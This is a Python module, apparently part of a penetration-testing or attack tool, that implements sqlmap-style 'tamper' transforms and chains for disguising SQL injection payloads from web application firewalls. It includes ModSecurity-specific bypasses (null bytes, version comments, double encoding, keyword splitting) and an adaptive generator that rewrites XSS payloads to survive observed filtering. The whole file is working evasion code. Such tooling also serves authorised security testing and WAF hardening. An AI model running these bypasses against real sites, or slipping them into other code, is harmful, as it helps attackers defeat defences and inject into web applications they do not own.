"""Tamper-script WAF bypass engine.

Implements sqlmap-style tamper transformations that mutate injection
payloads to evade WAF signature matching. Each tamper is a pure function
that transforms a payload string. Transformations can be chained (applied
in sequence) to combine bypass techniques — exactly as sqlmap's ``--tamper``
option chains multiple scripts.

The tampers are designed to preserve the *semantics* of the injection while
changing its *syntax* so that signature-based WAFs (which match on literal
SQL keywords, spacing, and quote patterns) do not recognize the payload.
"""
from __future__ import annotations

import random
import re
import string

# --------------------------------------------------------------------------- #
# Individual tamper transforms
# --------------------------------------------------------------------------- #


def space2comment(payload: str) -> str:
    """Replace spaces with inline comments (``/**/``).

    WAFs rarely parse ``/**/`` as whitespace inside SQL, but the database
    treats it as a space separator. This is sqlmap's most-used tamper.
    """
    return payload.replace(" ", "/**/")


def random_case(payload: str) -> str:
    """Randomize the case of SQL keywords (``SELECT`` → ``sElEcT``).

    Case-insensitive databases accept mixed-case keywords, but WAF signature
    rules that match ``SELECT`` (uppercase) will miss ``sElEcT``.
    """
    # Keywords to randomize — only the letters, preserving the word boundaries.
    keywords = [
        "SELECT", "UNION", "AND", "OR", "FROM", "WHERE", "INSERT",
        "UPDATE", "DELETE", "DROP", "TABLE", "INTO", "VALUES", "SLEEP",
        "BENCHMARK", "EXTRACTVALUE", "UPDATEXML", "CONCAT", "DUAL",
    ]
    out = payload
    for kw in keywords:
        out = re.sub(
            r"\b" + kw + r"\b",
            lambda m: "".join(
                random.choice([c.upper(), c.lower()]) for c in kw
            ),
            out,
            flags=re.IGNORECASE,
        )
    return out


def hex_encode_strings(payload: str) -> str:
    """Convert single-quoted string literals to hex literals (``'x'`` → ``0x78``).

    MySQL accepts ``0x...`` hex literals as string equivalents. WAFs that
    match on quote-breaking patterns (``' OR``) will not trigger on
    hex-encoded variants.
    """
    def _replace(match):
        s = match.group(1)
        try:
            # Only encode printable ASCII to keep the hex literal valid.
            encoded = "".join(f"{ord(c):02x}" for c in s)
            return f"0x{encoded}"
        except (ValueError, TypeError):
            return match.group(0)
    return re.sub(r"'([^'\\]*)'", _replace, payload)


def char_encode(payload: str) -> str:
    """Encode characters using ``CHAR()`` function calls.

    ``CHAR(79,82)`` is equivalent to ``OR`` in MySQL/MSSQL. WAFs that match
    on literal ``OR`` will miss the ``CHAR()`` form.
    """
    # Encode space and common SQL keywords' characters.
    # We only encode standalone spaces between SQL keywords, preserving
    # the overall structure.
    def _replace_space(match):
        return "CHAR(32)"
    # Replace spaces that appear between word characters (SQL keyword separators)
    out = re.sub(r"(?<=\w)\s(?=\w)", _replace_space, payload)
    return out


def double_url_encode(payload: str) -> str:
    """Double-encode special characters (``%`` → ``%25``).

    Some WAFs decode once and check the result; double encoding means the
    WAF sees the encoded form while the backend decodes twice.
    """
    from urllib.parse import quote
    # Quote with safe='' to encode everything, then quote again.
    return quote(quote(payload, safe=""), safe="")


def suffix_comment(payload: str) -> str:
    """Append a benign comment to the payload.

    Adds ``/*!00000*/`` after the payload — MySQL interprets the version
    comment as a no-op, but WAFs may not parse it and may treat the payload
    differently (some WAFs strip it, causing a mismatch in signature
    matching).
    """
    return payload + "/*!00000*/"


def prefix_space(payload: str) -> str:
    """Prefix the payload with a tab character.

    Some WAFs do not strip tabs before signature matching, causing the
    literal tab to break the signature. The database treats the tab as
    whitespace.
    """
    return "\t" + payload


def equals_to_space(payload: str) -> str:
    """Replace ``=`` with ``LIKE`` where appropriate (MySQL-compatible).

    ``WHERE a=1`` → ``WHERE a LIKE 1`` in MySQL. WAFs matching on ``=``
    in boolean conditions may miss the ``LIKE`` form.
    """
    # Replace = in comparison contexts (a=b, 1=1) but not in function calls
    # or string assignments.  This is conservative: only replace = between
    # digits or quoted values.
    out = re.sub(r"(?<=\d)\s*=\s*(?=\d)", " LIKE ", payload)
    out = re.sub(r"(?<=')\s*=\s*(?=')", " LIKE ", out)
    return out


def mid_comment(payload: str) -> str:
    """Insert a comment inside SQL keywords (``UNION`` → ``UN/**/ION``).

    Breaks up keyword signatures that WAFs match on.  The database
    interprets the comment as a no-op, so ``UN/**/ION`` is still ``UNION``.
    """
    keywords = [
        "UNION", "SELECT", "AND", "OR", "INSERT", "UPDATE", "DELETE",
        "FROM", "WHERE", "SLEEP", "BENCHMARK",
    ]
    out = payload
    for kw in keywords:
        # Split the keyword in the middle and insert a comment.
        # e.g. UNION → UN/**/ION
        mid = len(kw) // 2
        parts = kw[:mid], kw[mid:]
        replacement = f"{parts[0]}/**/{parts[1]}"
        out = re.sub(
            r"\b" + kw + r"\b",
            replacement,
            out,
            flags=re.IGNORECASE,
        )
    return out


# --------------------------------------------------------------------------- #
# Tamper registry
# --------------------------------------------------------------------------- #

# All available tamper transforms, keyed by name.
TAMPER_TRANSFORMS = {
    "space2comment": space2comment,
    "random_case": random_case,
    "hex_encode_strings": hex_encode_strings,
    "char_encode": char_encode,
    "double_url_encode": double_url_encode,
    "suffix_comment": suffix_comment,
    "prefix_space": prefix_space,
    "equals_to_space": equals_to_space,
    "mid_comment": mid_comment,
}

# Tamper chains that are known to be effective against common WAFs.
# Each chain is a list of tamper names applied in sequence.
TAMPER_CHAINS = {
    # Basic space obfuscation
    "space_comment": ["space2comment"],
    # Keyword case randomization + space comments
    "case_space": ["random_case", "space2comment"],
    # Mid-keyword comments + space comments (strong against keyword WAFs)
    "mid_space": ["mid_comment", "space2comment"],
    # Hex encoding + space comments (strong against quote-based WAFs)
    "hex_space": ["hex_encode_strings", "space2comment"],
    # Full chain: mid-comment + case random + space comments
    "full_bypass": ["mid_comment", "random_case", "space2comment"],
    # Double encoding for strict WAFs
    "double_encode": ["double_url_encode"],
    # CHAR() encoding + space comments
    "char_space": ["char_encode", "space2comment"],
    # All-in-one: mid-comment, case random, hex encode, space comments
    "maximum": ["mid_comment", "random_case", "hex_encode_strings",
                "space2comment"],
}


def apply_tamper(payload: str, tamper_name: str) -> str:
    """Apply a single tamper transform by name."""
    if tamper_name not in TAMPER_TRANSFORMS:
        raise ValueError(f"unknown tamper: {tamper_name}")
    return TAMPER_TRANSFORMS[tamper_name](payload)


def apply_chain(payload: str, chain_name: str) -> str:
    """Apply a named tamper chain (list of transforms) to a payload."""
    if chain_name not in TAMPER_CHAINS:
        raise ValueError(f"unknown tamper chain: {chain_name}")
    result = payload
    for tamper in TAMPER_CHAINS[chain_name]:
        result = TAMPER_TRANSFORMS[tamper](result)
    return result


def apply_chain_list(payload: str, chain: list) -> str:
    """Apply a list of tamper names (custom chain) to a payload."""
    result = payload
    for tamper in chain:
        if tamper not in TAMPER_TRANSFORMS:
            raise ValueError(f"unknown tamper: {tamper}")
        result = TAMPER_TRANSFORMS[tamper](result)
    return result


def all_tamper_names() -> list:
    return list(TAMPER_TRANSFORMS.keys())


def all_chain_names() -> list:
    return list(TAMPER_CHAINS.keys())


# --------------------------------------------------------------------------- #
# ModSecurity-specific bypass transforms
# --------------------------------------------------------------------------- #
# ModSecurity (libmodsecurity / OWASP CRS) uses regex-based signature rules
# that match on literal SQL/HTML patterns. These transforms target the
# specific weaknesses of ModSecurity's default rule set:
#   - Case-insensitive matching is NOT always enabled → case variation bypasses
#   - Inline comments split keyword signatures → ModSecurity often fails to
#     reassemble them
#   - URL-encoded and double-encoded variants evade literal pattern matches
#   - ModSecurity strips certain characters but misses others → we exploit
#     the gaps (e.g., null bytes, backslash-escaped quotes, tab/newline)
#   - Version-gated inline comments (/*!50000*/) are not parsed by ModSecurity


def modsec_case_bypass(payload: str) -> str:
    """ModSecurity case-variation bypass.

    ModSecurity's default CRS matches keywords case-insensitively, but many
    deployments have case-sensitive rules. Alternating case on SQL keywords
    and HTML tag names bypasses case-sensitive rules while the database /
    browser still parses them correctly.
    """
    # SQL keywords — alternate case per character
    sql_keywords = [
        "SELECT", "UNION", "AND", "OR", "FROM", "WHERE", "INSERT",
        "UPDATE", "DELETE", "DROP", "TABLE", "INTO", "VALUES", "SLEEP",
        "BENCHMARK", "EXTRACTVALUE", "UPDATEXML", "CONCAT", "DUAL",
    ]
    out = payload
    for kw in sql_keywords:
        # Alternate: first char upper, second lower, etc.
        transformed = "".join(
            c.upper() if i % 2 == 0 else c.lower()
            for i, c in enumerate(kw)
        )
        out = re.sub(r"\b" + kw + r"\b", transformed, out,
                     flags=re.IGNORECASE)
    # HTML tags — uppercase first letter, lowercase rest
    out = re.sub(r"<([a-zA-Z]+)",
                 lambda m: "<" + m.group(1)[0].upper() + m.group(1)[1:].lower(),
                 out, flags=re.IGNORECASE)
    return out


def modsec_comment_split(payload: str) -> str:
    """ModSecurity comment-splitting bypass.

    Inserts inline comments inside SQL keywords and HTML tag names.
    ModSecurity's regex rules match on the full keyword; a split keyword
    like ``SEL/**/ECT`` or ``<scr/**/ipt>`` does not match the signature
    but is still parsed correctly by the database / browser.
    """
    sql_keywords = [
        "SELECT", "UNION", "AND", "OR", "INSERT", "UPDATE", "DELETE",
        "FROM", "WHERE", "SLEEP", "BENCHMARK", "EXTRACTVALUE", "UPDATEXML",
    ]
    out = payload
    for kw in sql_keywords:
        mid = len(kw) // 2
        replacement = f"{kw[:mid]}/**/{kw[mid:]}"
        out = re.sub(r"\b" + kw + r"\b", replacement, out,
                     flags=re.IGNORECASE)
    # Split HTML tag names: <script> → <scr/**/ipt>
    out = re.sub(r"<([a-zA-Z]+)>",
                 lambda m: "<" + m.group(1)[:2] + "/**/" + m.group(1)[2:] + ">",
                 out, flags=re.IGNORECASE)
    return out


def modsec_null_byte(payload: str) -> str:
    """ModSecurity null-byte bypass.

    Inserts null bytes (%00) inside keywords. ModSecurity often strips
    null bytes before matching, but some rules do not — and the database
    treats the null byte as a no-op, so the payload still executes.
    """
    sql_keywords = ["SELECT", "UNION", "AND", "OR", "FROM", "WHERE",
                    "SLEEP", "BENCHMARK"]
    out = payload
    for kw in sql_keywords:
        mid = len(kw) // 2
        replacement = f"{kw[:mid]}\x00{kw[mid:]}"
        out = re.sub(r"\b" + kw + r"\b", replacement, out,
                     flags=re.IGNORECASE)
    return out


def modsec_backslash_quote(payload: str) -> str:
    """ModSecurity backslash-quote bypass.

    Escapes quotes with backslashes (\\' instead of '). ModSecurity rules
    that match on unescaped quote patterns miss the backslash-escaped
    form, while MySQL still interprets \\' as a quote.
    """
    return payload.replace("'", "\\'").replace('"', '\\"')


def modsec_tab_newline(payload: str) -> str:
    """ModSecurity whitespace-bypass.

    Replaces spaces with tabs and newlines. ModSecurity rules that match
    on literal spaces miss tab/newline separators, but the database treats
    them as equivalent whitespace.
    """
    out = payload.replace(" ", "\t")
    # Insert newlines between keyword and its argument
    out = re.sub(r"\b(AND|OR|SELECT|UNION|FROM|WHERE)\s",
                 lambda m: m.group(1) + "\n", out, flags=re.IGNORECASE)
    return out


def modsec_version_comment(payload: str) -> str:
    """ModSecurity version-comment bypass.

    Wraps SQL keywords in MySQL version-gated inline comments
    (/*!50000KEYWORD*/). ModSecurity does not parse these — it sees the
    comment text, not the keyword — but MySQL executes the keyword.
    """
    sql_keywords = ["SELECT", "UNION", "AND", "OR", "FROM", "WHERE",
                    "SLEEP", "BENCHMARK", "INSERT", "UPDATE", "DELETE"]
    out = payload
    for kw in sql_keywords:
        out = re.sub(
            r"\b" + kw + r"\b",
            f"/*!50000{kw}*/",
            out,
            flags=re.IGNORECASE,
        )
    return out


def modsec_double_encode(payload: str) -> str:
    """ModSecurity double-URL-encoding bypass.

    ModSecurity decodes URL encoding once before matching. Double-encoding
    (%2527 → %27 after one decode) means ModSecurity sees %27 while the
    backend sees ' after two decodes.
    """
    from urllib.parse import quote
    return quote(quote(payload, safe=""), safe="")


# Register the ModSecurity-specific transforms
TAMPER_TRANSFORMS.update({
    "modsec_case_bypass": modsec_case_bypass,
    "modsec_comment_split": modsec_comment_split,
    "modsec_null_byte": modsec_null_byte,
    "modsec_backslash_quote": modsec_backslash_quote,
    "modsec_tab_newline": modsec_tab_newline,
    "modsec_version_comment": modsec_version_comment,
    "modsec_double_encode": modsec_double_encode,
})

# ModSecurity-specific bypass chains
TAMPER_CHAINS.update({
    "modsec_case_comment": ["modsec_case_bypass", "modsec_comment_split"],
    "modsec_full": ["modsec_case_bypass", "modsec_comment_split",
                    "modsec_version_comment"],
    "modsec_encode_split": ["modsec_double_encode", "modsec_comment_split"],
    "modsec_maximum": ["modsec_case_bypass", "modsec_comment_split",
                       "modsec_version_comment", "modsec_double_encode"],
})


# --------------------------------------------------------------------------- #
# Adaptive payload generator
# --------------------------------------------------------------------------- #
# Observes what the server/WAF does to a payload and generates adapted
# variants that compensate. E.g., if "<" is stripped from the response,
# generate payloads with doubled "<" or alternative tag breakers so that
# after stripping, the tag still forms. This is the on-the-fly adaptation
# sqlmap does with its heuristic payload modification.


def detect_filtering(observed_payload: str, reflected_body: str) -> dict:
    """Analyze what filtering the server applied to a payload.

    Compares the original payload to the reflected body to determine which
    characters were stripped, escaped, or modified. Returns a dict of
    filtering observations that the adaptive generator uses to craft
    compensating payloads.
    """
    observations = {
        "stripped_chars": set(),
        "escaped_chars": set(),
        "case_changed": False,
        "truncated": False,
    }
    low_body = reflected_body.lower()

    # Check for stripping: characters in payload but absent from reflection
    for ch in observed_payload:
        if ch and ch.isascii() and not ch.isalnum() \
                and ch.lower() not in low_body:
            observations["stripped_chars"].add(ch)

    # Check for escaping: entity-encoded forms in the reflection
    escape_map = {
        "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;",
        "&": "&amp;",
    }
    for orig, escaped in escape_map.items():
        if escaped in reflected_body and orig not in reflected_body:
            observations["escaped_chars"].add(orig)

    # Check for case changes
    if observed_payload != observed_payload.lower():
        if observed_payload.lower() in low_body and observed_payload not in reflected_body:
            observations["case_changed"] = True

    # Check for truncation
    if len(reflected_body) < len(observed_payload) * 0.5:
        observations["truncated"] = True

    return observations


def adapt_payload(payload: str, observations: dict) -> str:
    """Adapt a payload to compensate for observed filtering.

    Generates a variant of the payload that survives the observed filtering:
    - If "<" is stripped: double it (<< → < after one strip) or use
      alternative tag breakers (e.g., </script><script> uses tag closing
      rather than a raw <)
    - If "'" is escaped: use double quotes or backslash-escaped quotes
    - If " " is stripped: use tabs, newlines, or inline comments
    - If the payload is truncated: shorten it or use a minimal variant
    """
    adapted = payload

    # Stripping compensation: double stripped characters
    stripped = observations.get("stripped_chars", set())
    if "<" in stripped:
        # Double < so one strip leaves one: <<script> → <script>
        adapted = adapted.replace("<", "<<")
    if ">" in stripped:
        adapted = adapted.replace(">", ">>")
    if "'" in stripped:
        # Use double quotes instead of single quotes
        adapted = adapted.replace("'", '"')
        # If double quotes also stripped, use backslash-escaped
        if '"' in stripped:
            adapted = adapted.replace("'", "\\'")
    if '"' in stripped:
        adapted = adapted.replace('"', "'")
    if " " in stripped:
        adapted = adapted.replace(" ", "\t")
    if ";" in stripped:
        adapted = adapted.replace(";", "--")

    # Escaping compensation: if chars are HTML-escaped, use encoding that
    # survives escaping (e.g., decimal/hex character references)
    escaped = observations.get("escaped_chars", set())
    if "<" in escaped:
        # Use JS-context payload that doesn't need < (e.g., javascript: URL)
        if "javascript:" not in adapted.lower():
            adapted = "javascript:alert(1)" + adapted
    if "'" in escaped and '"' in escaped:
        # Both quote types escaped: use backslash-escaped or no quotes
        adapted = adapted.replace("'", "\\'").replace('"', '\\"')

    # Truncation compensation: use a shorter payload
    if observations.get("truncated"):
        # Keep only the essential tag + marker
        marker_match = re.search(r"xss\d{4}", adapted)
        if marker_match:
            marker = marker_match.group(0)
            adapted = f"<script>alert('{marker}')</script>"

    return adapted


def generate_adaptive_variants(payload: str, reflected_body: str,
                               max_variants: int = 5) -> list:
    """Generate a set of adapted payload variants based on observed filtering.

    Sends the original payload, observes the filtering, then generates
    compensating variants. Returns a list of adapted payloads (including
    the original if no adaptation is needed).
    """
    observations = detect_filtering(payload, reflected_body)

    variants = [payload]

    # If no filtering detected, return just the original
    if not observations["stripped_chars"] and not observations["escaped_chars"]:
        return variants

    # Generate adapted variant
    adapted = adapt_payload(payload, observations)
    if adapted != payload and adapted not in variants:
        variants.append(adapted)

    # Generate additional variants for common filtering scenarios
    stripped = observations["stripped_chars"]
    escaped = observations["escaped_chars"]

    # If < is stripped: try mutation-XSS style (no raw < needed)
    if "<" in stripped:
        # Try a payload that uses </script> to break out of script context
        # without needing a raw < (browsers auto-close script tags)
        marker_match = re.search(r"xss\d{4}", payload)
        if marker_match:
            marker = marker_match.group(0)
            no_lt_variant = f"</script><script>alert('{marker}')</script>"
            if no_lt_variant not in variants:
                variants.append(no_lt_variant)

    # If quotes are stripped: try no-quote payloads
    if "'" in stripped or '"' in stripped:
        marker_match = re.search(r"xss\d{4}", payload)
        if marker_match:
            marker = marker_match.group(0)
            no_quote = f"<script>alert(String.fromCharCode({ord(marker[0])}))</script>"
            if no_quote not in variants:
                variants.append(no_quote)

    return variants[:max_variants]


def select_modsec_chain() -> str:
    """Return the recommended tamper chain for ModSecurity.

    ModSecurity's default CRS is most effectively bypassed with a
    combination of case variation, comment splitting, and version-gated
    inline comments. Returns the chain name.
    """
    return "modsec_full"
